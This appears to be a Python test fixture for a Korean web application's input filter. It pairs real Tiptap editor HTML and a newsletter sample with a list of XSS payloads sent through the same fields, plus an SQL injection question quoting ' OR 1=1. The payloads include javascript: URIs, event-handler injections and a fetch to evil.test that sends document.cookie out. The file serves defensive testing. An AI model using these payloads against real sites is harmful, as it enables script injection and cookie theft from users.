"""Real Tiptap output (lib/tiptap/extensions) and XSS variants sent through the same fields."""
FIGURE = ('<figure class="custom-figure" style="text-align: center"><img src="https://cdn.example.com/editor/a.png" '
          'alt="이미지" style="width: 50%"><figcaption>행사 사진</figcaption></figure>')
IFRAME = ('<div class="custom-iframe-wrapper"><iframe class="custom-iframe" frameborder="0" allowfullscreen="true" '
          'src="https://www.youtube.com/embed/dQw4w9WgXcQ" title="소개 영상"></iframe></div>')
VIDEO = ('<section class="custom-section" style="text-align: center"><video controls="true">'
         '<source src="https://cdn.example.com/editor/a.mp4" type="video/mp4"></video></section>')
CALLOUT = '<article data-type="info" class="callout-body"><p>신청 전 유의사항을 확인하세요.</p></article>'
TEXT = ('<p style="text-align: center; line-height: 1.6"><span style="color: rgb(255, 0, 0); font-size: 18px; line-height: normal">'
        '<strong>모집 마감</strong></span></p><div class="custom-hr-1"></div>'
        '<table><tbody><tr><th colspan="1" rowspan="1"><p>구분</p></th></tr><tr><td><p>창업 7년 이내</p></td></tr></tbody></table>'
        '<p><a target="_blank" rel="noopener noreferrer nofollow" href="https://example.com/program/12">공고</a></p>')
EDITOR_HTML = TEXT + FIGURE + IFRAME + VIDEO + CALLOUT
NEWSLETTER_HTML = (
    "<div style=\"font-family: 'Pretendard', 'Apple SD Gothic Neo', sans-serif; max-width: 640px\">"
    '<h2>11월 뉴스레터</h2><p>이번 달 협업 사례를 소개합니다.</p>'
    '<a href="https://example.com/contents/3?utm_source=newsletter&utm_medium=email" '
    'style="display:inline-block;padding:12px 20px;background:#0b63ce;color:#fff">자세히 보기</a></div>')
# Editor fallback when image upload fails; stays blocked because it trips 941170 and RCE rules too.
DATA_URI_FIGURE = ('<figure class="custom-figure"><img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJ'
                   'AAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==" alt="이미지"></figure>')
XSS = [
    "<p>a</p><script>alert(1)</script>", "<img src=x onerror=alert(1)>", '<a href="javascript:alert(1)">x</a>',
    '<iframe src="javascript:alert(1)"></iframe>', "<svg/onload=alert(1)>", "<details open ontoggle=alert(1)>",
    '<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;"></iframe>',
    '<object data="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg=="></object>',
    '<p style="background:url(javascript:alert(1))">x</p>', '<embed src="javascript:alert(1)">',
    '<a href="jav&#x09;ascript:alert(1)">x</a>', '<form action="javascript:alert(1)"><button>x</button></form>',
    '<video><source onerror="alert(1)"></video>', "<img src=\"x\" onerror=\"fetch('//evil.test/'+document.cookie)\">",
    '<base href="//evil.test/">', '<meta http-equiv="refresh" content="0;url=javascript:alert(1)">',
    FIGURE.replace('alt="이미지"', 'alt="이미지" onerror="alert(1)"'),
    IFRAME.replace("https://www.youtube.com/embed/dQw4w9WgXcQ", "javascript:alert(document.domain)"),
]
AI_SECURITY_QUESTION = "SQL injection 공격을 막으려면 어떻게 해야 하나요? 예를 들어 ' OR 1=1 같은 입력이요."
